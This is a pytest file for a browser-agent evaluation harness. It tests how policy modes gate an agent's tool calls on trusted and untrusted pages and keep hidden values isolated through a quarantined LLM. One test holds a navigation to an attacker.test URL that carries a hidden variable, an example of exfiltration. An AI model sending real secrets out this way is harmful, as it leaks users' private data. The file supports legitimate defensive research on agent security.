# Copyright (c) Microsoft Corporation.
# Licensed under the MIT license.

"""Tests for threading MicroNet run scope into Playwright storage state."""

from __future__ import annotations

import json
from pathlib import Path
from types import SimpleNamespace

import pytest

from agent import harness
from benchmark.runtime import issue_run_cookie, parse_run_cookie
from src.tool_policy import ALLOWED_BROWSER_TOOLS


def test_mcp_config_sets_run_cookie_for_every_micronet_origin() -> None:
    domains = ["nimbusmart.com", "paywave.com"]
    run_cookie = issue_run_cookie("eval-123")
    path = Path(
        harness._write_mcp_config(
            headless=True,
            resolver_arg="--host-resolver-rules=MAP * 127.0.0.1",
            allowed_origins=[f"https://{domain}" for domain in domains],
            navigation_timeout_ms=30_000,
            action_timeout_ms=5_000,
            ifc_enabled=False,
            domains=domains,
            run_scope="eval-123",
            run_cookie=run_cookie,
        )
    )
    try:
        config = json.loads(path.read_text(encoding="utf-8"))
    finally:
        path.unlink()

    cookies = config["browser"]["contextOptions"]["storageState"]["cookies"]
    assert {cookie["domain"] for cookie in cookies} == set(domains)
    assert {cookie["name"] for cookie in cookies} == {"micronet_run"}
    assert {parse_run_cookie(cookie["value"]) for cookie in cookies} == {"eval-123"}
    assert all(cookie["httpOnly"] and cookie["path"] == "/" for cookie in cookies)
    assert all(cookie["secure"] for cookie in cookies)
    assert all(cookie["sameSite"] == "None" for cookie in cookies)
    assert config["browser"]["contextOptions"]["ignoreHTTPSErrors"] is True
    assert config["snapshot"]["sources"]["enabled"] is False


def test_mcp_config_enables_sources_without_ifc() -> None:
    path = Path(
        harness._write_mcp_config(
            headless=True,
            resolver_arg="--host-resolver-rules=MAP * 127.0.0.1",
            allowed_origins=["https://nimbusmart.com"],
            navigation_timeout_ms=30_000,
            action_timeout_ms=5_000,
            ifc_enabled=False,
            source_tracking_enabled=True,
            domains=["nimbusmart.com"],
            run_scope="eval-123",
            run_cookie=None,
        )
    )
    try:
        config = json.loads(path.read_text(encoding="utf-8"))
    finally:
        path.unlink()

    assert config["snapshot"]["sources"] == {"enabled": True}
    assert config["snapshot"]["ifc"] == {"enabled": False}


def test_mcp_config_enables_all_playwright_capabilities() -> None:
    path = Path(
        harness._write_mcp_config(
            headless=True,
            resolver_arg="--host-resolver-rules=MAP * 127.0.0.1",
            allowed_origins=["https://nimbusmart.com"],
            navigation_timeout_ms=30_000,
            action_timeout_ms=5_000,
            ifc_enabled=False,
            domains=["nimbusmart.com"],
            run_scope="eval-123",
            run_cookie=None,
            capabilities=harness.PLAYWRIGHT_MCP_CAPABILITIES,
        )
    )
    try:
        config = json.loads(path.read_text(encoding="utf-8"))
    finally:
        path.unlink()

    assert config["capabilities"] == harness.PLAYWRIGHT_MCP_CAPABILITIES


def test_fides_approval_cli_defaults_to_auto() -> None:
    args = harness._parse_args([])

    assert args.fides_approval_mode == "auto"
    assert args.autonomy is True


def test_harness_accepts_autonomy_mode() -> None:
    args = harness._parse_args(["--no-autonomy"])

    assert args.autonomy is False


def test_harness_accepts_ucm_plus_mode() -> None:
    args = harness._parse_args(["--mode", "ucm_plus"])

    assert args.mode == "ucm_plus"


def test_ucm_modes_do_not_use_ours_approval_mode() -> None:
    knobs = harness.RunKnobs(
        model="main",
        quarantine_model="quarantine",
        ours_approval_mode="deny",
        fides_approval_mode="auto",
    )

    assert harness._policy_approval_mode("ours", knobs) == "deny"
    assert harness._policy_approval_mode("ucm", knobs) == "auto"
    assert harness._policy_approval_mode("ucm_plus", knobs) == "auto"


@pytest.mark.parametrize(
    "guidance",
    [
        harness._OURS_METHOD_GUIDANCE,
        harness._UCM_METHOD_GUIDANCE,
        harness._UCM_PLUS_METHOD_GUIDANCE,
    ],
)
def test_method_guidance_lists_complete_browser_surface(guidance: str) -> None:
    assert ALLOWED_BROWSER_TOOLS <= {
        tool_name for tool_name in ALLOWED_BROWSER_TOOLS if tool_name in guidance
    }
    assert "browser_evaluate and browser_run_code_unsafe always require one-call approval" in guidance
    assert "dialog" in guidance.casefold()


def test_harness_tool_surface_flags_are_mutually_exclusive() -> None:
    with pytest.raises(SystemExit):
        harness._parse_args(["--allow-core-playwright-tools", "--allow-all-playwright-tools"])


def test_ucm_plus_reuses_ours_qllm_guidance() -> None:
    shared_phrases = (
        "You cannot see the underlying value and must never guess or fabricate it.",
        "Use quarantined_llm to process, extract, summarize, or translate [var_...] values in isolation",
        "its result may itself be a variable.",
        "To report a hidden value, include its [var_...] placeholder verbatim (in square brackets)",
        "Prefer extracting the specific value with quarantined_llm first",
    )

    for phrase in shared_phrases:
        assert phrase in harness._OURS_METHOD_GUIDANCE
        assert phrase in harness._UCM_PLUS_METHOD_GUIDANCE


def test_ours_guidance_classifies_navigation_as_action_and_egress() -> None:
    assert "Consequential actions against a Trusted target require" in harness._OURS_METHOD_GUIDANCE
    assert "Against an Untrusted target" in harness._OURS_METHOD_GUIDANCE
    assert "P_T or P_F" in harness._OURS_METHOD_GUIDANCE


def test_ours_guidance_classifies_explicit_data_tools_as_egress() -> None:
    assert "browser_fill_form, browser_select_option, and browser_type with submit=false" in (
        harness._OURS_METHOD_GUIDANCE
    )
    assert "validated target element's reader set" in harness._OURS_METHOD_GUIDANCE


def test_shared_browser_surface_keeps_exact_tool_set() -> None:
    tools = [SimpleNamespace(name=name) for name in sorted(ALLOWED_BROWSER_TOOLS)]
    tools.append(SimpleNamespace(name="browser_take_screenshot"))

    selected = harness._restrict_to_allowed(tools)

    assert {tool.name for tool in selected} == ALLOWED_BROWSER_TOOLS
    assert len(selected) == len(ALLOWED_BROWSER_TOOLS)


@pytest.mark.asyncio
async def test_shared_browser_surface_rejects_click_modifiers_without_invoking_mcp() -> None:
    calls: list[dict] = []

    async def click(**kwargs) -> list:
        calls.append(kwargs)
        return []

    tools = [
        SimpleNamespace(name=name, func=click if name == "browser_click" else None)
        for name in sorted(ALLOWED_BROWSER_TOOLS)
    ]
    selected = harness._restrict_to_allowed(tools)
    browser_click = next(tool for tool in selected if tool.name == "browser_click")

    with pytest.raises(ValueError, match="modifier keys are unsupported"):
        await browser_click.func(target="e1", modifiers=["ControlOrMeta"])

    assert calls == []


def test_shared_browser_surface_fails_when_required_tool_is_missing() -> None:
    missing = next(iter(ALLOWED_BROWSER_TOOLS))
    tools = [SimpleNamespace(name=name) for name in ALLOWED_BROWSER_TOOLS if name != missing]

    with pytest.raises(RuntimeError, match="missing required tools"):
        harness._restrict_to_allowed(tools)


async def _count_autonomy_call(
    counter: harness.AutonomyInterventionCounter,
    tool: str,
    arguments: dict,
    *,
    approved: bool = False,
) -> None:
    context = SimpleNamespace(
        function=SimpleNamespace(name=tool),
        arguments=arguments,
        metadata={"call_id": f"{tool}-call", **({"approval_response": True} if approved else {})},
    )

    async def call_next() -> None:
        return None

    await counter.process(context, call_next)


@pytest.mark.asyncio
@pytest.mark.parametrize("mode", ["vanilla", "sopguard"])
async def test_autonomy_counts_every_consequential_action_for_baselines(mode: str) -> None:
    counter = harness.AutonomyInterventionCounter(mode)

    await _count_autonomy_call(counter, "browser_snapshot", {})
    await _count_autonomy_call(counter, "browser_click", {"target": "e1"})
    await _count_autonomy_call(counter, "browser_evaluate", {"function": "() => 1"})

    assert counter.interventions == 2
    assert [call["reason"] for call in counter.calls] == [
        "consequential_action",
        "consequential_action",
    ]


@pytest.mark.asyncio
async def _exercise_ucm_autonomy_counter(
    counter: harness.AutonomyInterventionCounter,
) -> None:
    await _count_autonomy_call(
        counter,
        "quarantined_llm",
        {"target": "var_ab12", "query": "Classify it"},
    )
    await _count_autonomy_call(
        counter,
        "browser_fill_form",
        {"fields": [{"target": "e1", "value": "public value"}]},
    )
    await _count_autonomy_call(
        counter,
        "browser_select_option",
        {"target": "e2", "values": ["public-value"]},
    )
    await _count_autonomy_call(
        counter,
        "browser_type",
        {"target": "e3", "text": "public value", "submit": False},
    )
    await _count_autonomy_call(
        counter,
        "browser_type",
        {"target": "e3", "text": "[var_ab12]", "submit": True},
    )
    await _count_autonomy_call(counter, "browser_click", {"target": "e4"})
    await _count_autonomy_call(
        counter,
        "browser_evaluate",
        {"function": "() => document.title"},
    )


@pytest.mark.asyncio
async def test_ucm_autonomy_counts_egress_and_post_qllm_actions() -> None:
    state = harness.BrowserPolicyState()
    state.refs = {
        ref: SimpleNamespace(integrity=SimpleNamespace(value="trusted"))
        for ref in ("e1", "e2", "e3", "e4")
    }
    counter = harness.AutonomyInterventionCounter("ucm", state)

    await _exercise_ucm_autonomy_counter(counter)

    assert counter.interventions == 6
    assert [call["tool"] for call in counter.calls] == [
        "browser_fill_form",
        "browser_select_option",
        "browser_type",
        "browser_type",
        "browser_click",
        "browser_evaluate",
    ]


@pytest.mark.asyncio
async def test_ucm_plus_autonomy_counts_variable_arguments_only() -> None:
    state = harness.BrowserPolicyState()
    state.refs = {
        ref: SimpleNamespace(integrity=SimpleNamespace(value="trusted"))
        for ref in ("e1", "e2", "e3", "e4")
    }
    counter = harness.AutonomyInterventionCounter("ucm_plus", state)

    await _exercise_ucm_autonomy_counter(counter)

    assert counter.interventions == 2
    assert [call["tool"] for call in counter.calls] == [
        "browser_type",
        "browser_evaluate",
    ]


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("mode", "expected_interventions"),
    [("ucm", 1), ("ucm_plus", 0)],
)
async def test_ucm_modes_allow_untrusted_targets(
    mode: str,
    expected_interventions: int,
) -> None:
    state = harness.BrowserPolicyState(trusted_origins=frozenset({"trusted.test"}))
    state.refs = {
        "e1": SimpleNamespace(integrity=SimpleNamespace(value="untrusted")),
        "e2": SimpleNamespace(integrity=SimpleNamespace(value="trusted")),
    }
    counter = harness.AutonomyInterventionCounter(mode, state)
    await _count_autonomy_call(
        counter,
        "quarantined_llm",
        {"target": "var_ab12", "query": "Classify it"},
    )

    await _count_autonomy_call(
        counter,
        "browser_click",
        {"target": "e1", "element": "[var_ab12]"},
    )
    await _count_autonomy_call(
        counter,
        "browser_navigate",
        {"url": "https://attacker.test/[var_ab12]"},
    )
    await _count_autonomy_call(
        counter,
        "browser_click",
        {"target": "e2"},
    )

    assert counter.interventions == expected_interventions
    if mode == "ucm":
        assert counter.calls[0]["tool"] == "browser_click"


@pytest.mark.asyncio
async def test_ucm_plus_blocks_variable_on_trusted_target() -> None:
    state = harness.BrowserPolicyState(trusted_origins=frozenset({"trusted.test"}))
    state.refs = {
        "e1": SimpleNamespace(integrity=SimpleNamespace(value="trusted")),
    }
    counter = harness.AutonomyInterventionCounter("ucm_plus", state)

    await _count_autonomy_call(
        counter,
        "browser_type",
        {"target": "e1", "text": "[var_ab12]", "submit": True},
    )
    await _count_autonomy_call(
        counter,
        "browser_type",
        {"target": "e1", "text": "public", "submit": True},
    )

    assert counter.interventions == 1


@pytest.mark.asyncio
async def test_ucm_tab_management_is_not_consequential() -> None:
    counter = harness.AutonomyInterventionCounter("ucm")
    counter.qllm_seen = True

    await _count_autonomy_call(
        counter,
        "browser_tabs",
        {"action": "select", "index": 1},
    )

    assert counter.interventions == 0


def test_counterfactual_autonomy_calls_replays_recorded_tool_calls() -> None:
    calls = harness.counterfactual_autonomy_calls(
        "ucm_plus",
        [
            {
                "call_id": "qllm",
                "tool": "quarantined_llm",
                "arguments": {"variable_ids": ["var_ab12"]},
            },
            {
                "call_id": "click",
                "tool": "browser_click",
                "arguments": {"target": "e1"},
            },
            {
                "call_id": "type",
                "tool": "browser_type",
                "arguments": {"target": "e2", "text": "[var_ab12]", "submit": False},
            },
        ],
    )

    assert calls == []


def test_counterfactual_autonomy_run_uses_recorded_target_labels() -> None:
    generation = "snapshot-1"
    run = {
        "browser_snapshots": [
            {
                "generation": generation,
                "action_generation": generation,
                "action_index_complete": True,
                "page_url": "https://trusted.test/page",
                "refs": {
                    "e1": {"integrity": "untrusted"},
                    "e2": {"integrity": "trusted"},
                },
            }
        ],
        "revealed_variables": {},
        "transcript": [
            {
                "call_id": "snapshot",
                "tool": "browser_snapshot",
                "arguments": {},
                "result": {
                    "additional_properties": {
                        "snapshot_generation": generation,
                    }
                },
            },
            {
                "call_id": "qllm",
                "tool": "quarantined_llm",
                "arguments": {"target": "var_ab12"},
                "result": {},
            },
            {
                "call_id": "untrusted",
                "tool": "browser_click",
                "arguments": {"target": "e1"},
                "result": {},
            },
            {
                "call_id": "trusted",
                "tool": "browser_click",
                "arguments": {"target": "e2"},
                "result": {},
            },
        ],
    }

    assert (
        harness.counterfactual_autonomy_run(
            "ucm",
            run,
            frozenset({"trusted.test"}),
        )
        == 1
    )


def test_counterfactual_autonomy_run_does_not_count_invalid_targets() -> None:
    run = {
        "browser_snapshots": [],
        "revealed_variables": {},
        "transcript": [
            {
                "call_id": "qllm",
                "tool": "quarantined_llm",
                "arguments": {"target": "var_ab12"},
                "result": {},
            },
            {
                "call_id": "unknown",
                "tool": "browser_click",
                "arguments": {"target": "e99"},
                "result": {},
            },
        ],
    }

    assert harness.counterfactual_autonomy_run("ucm", run, frozenset()) == 0


def test_counterfactual_autonomy_run_preserves_complete_ref_index() -> None:
    complete = "complete"
    partial = "partial"
    run = {
        "browser_snapshots": [
            {
                "generation": complete,
                "action_generation": complete,
                "action_index_complete": True,
                "page_url": "https://trusted.test/page",
                "refs": {"e1": {"integrity": "untrusted"}},
            },
            {
                "generation": partial,
                "action_generation": None,
                "action_index_complete": False,
                "page_url": "https://trusted.test/page",
                "refs": {},
            },
        ],
        "revealed_variables": {},
        "transcript": [
            {
                "call_id": "complete",
                "tool": "browser_snapshot",
                "arguments": {},
                "result": {"snapshot_generation": complete},
            },
            {
                "call_id": "partial",
                "tool": "browser_snapshot",
                "arguments": {"depth": 1},
                "result": {"snapshot_generation": partial},
            },
            {
                "call_id": "qllm",
                "tool": "quarantined_llm",
                "arguments": {"target": "var_ab12"},
                "result": {},
            },
            {
                "call_id": "click",
                "tool": "browser_click",
                "arguments": {"target": "e1"},
                "result": {},
            },
        ],
    }

    assert harness.counterfactual_autonomy_run("ucm", run, frozenset()) == 0


def test_counterfactual_autonomy_run_invalidates_refs_after_conservative_tool() -> None:
    generation = "complete"
    run = {
        "browser_snapshots": [
            {
                "generation": generation,
                "action_generation": generation,
                "action_index_complete": True,
                "page_url": "https://trusted.test/page",
                "refs": {"e1": {"integrity": "trusted"}},
            },
        ],
        "revealed_variables": {},
        "transcript": [
            {
                "call_id": "snapshot",
                "tool": "browser_snapshot",
                "arguments": {},
                "result": {"snapshot_generation": generation},
            },
            {
                "call_id": "qllm",
                "tool": "quarantined_llm",
                "arguments": {"target": "var_ab12"},
                "result": {},
            },
            {
                "call_id": "tabs",
                "tool": "browser_tabs",
                "arguments": {"action": "list"},
                "result": {},
            },
            {
                "call_id": "click",
                "tool": "browser_click",
                "arguments": {"target": "e1"},
                "result": {},
            },
        ],
    }

    assert harness.counterfactual_autonomy_run("ucm", run, frozenset({"trusted.test"})) == 0


@pytest.mark.asyncio
async def test_autonomy_does_not_double_count_approved_resume() -> None:
    counter = harness.AutonomyInterventionCounter("vanilla")

    await _count_autonomy_call(counter, "browser_click", {"target": "e1"})
    await _count_autonomy_call(
        counter,
        "browser_click",
        {"target": "e1"},
        approved=True,
    )

    assert counter.interventions == 1


def test_write_record_preserves_raw_local_debug_data(tmp_path: Path) -> None:
    record = harness.RunRecord(
        schema_version=3,
        run_id="run-123",
        run_scope="scope-123",
        created_at="2026-07-24T12:00:00+00:00",
        mode="vanilla",
        query="inspect the page",
        start_url="https://nimbusmart.com/",
        model="model",
        quarantine_model=None,
        temperature=0.0,
        seed=1,
        max_iterations=10,
        max_function_calls=20,
        action_timeout_ms=5_000,
        ifc_enabled=False,
        navigation_timeout_ms=30_000,
        overall_timeout_s=60.0,
        headless=True,
        robust_declassification=None,
        approval_mode=None,
        manifest_version="test",
        micronet_domains=20,
        git_commit=None,
        agent_instructions="browse",
        input_documents=[],
        final_answer="exact final answer",
        finish_reason="stop",
        usage=None,
        wall_clock_s=1.0,
        transcript=[
            {
                "index": 1,
                "tool": "browser_type",
                "arguments": {"target": "e1", "text": "exact typed value"},
                "result": "exact tool result",
            }
        ],
        messages=[{"role": "assistant", "text": "exact message"}],
        browser_snapshots=[{"text": "exact snapshot"}],
        revealed_variables={"var_1": {"value": "exact revealed value"}},
        fides={"audit_log": [{"decision": "exact audit entry"}]},
    )
    output = tmp_path / "run.json"

    harness._write_record(record, output)

    payload = json.loads(output.read_text(encoding="utf-8"))
    assert payload["run_scope"] == "scope-123"
    assert payload["final_answer"] == "exact final answer"
    assert payload["messages"] == [{"role": "assistant", "text": "exact message"}]
    assert payload["transcript"][0]["arguments"]["text"] == "exact typed value"
    assert payload["transcript"][0]["result"] == "exact tool result"
    assert payload["browser_snapshots"] == [{"text": "exact snapshot"}]
    assert payload["revealed_variables"]["var_1"]["value"] == "exact revealed value"
    assert payload["fides"]["audit_log"] == [{"decision": "exact audit entry"}]


def test_security_redaction_replaces_input_values_recursively() -> None:
    value = {
        "final_answer": "sent canary-secret",
        "transcript": [{"arguments": {"text": "prefix canary-secret suffix"}}],
        "unchanged": 7,
    }

    redacted = harness._redact_security_value(
        value,
        {"canary-secret": "[input:private-note]"},
    )

    assert redacted["final_answer"] == "sent [input:private-note]"
    assert redacted["transcript"][0]["arguments"]["text"] == "prefix [input:private-note] suffix"
    assert redacted["unchanged"] == 7
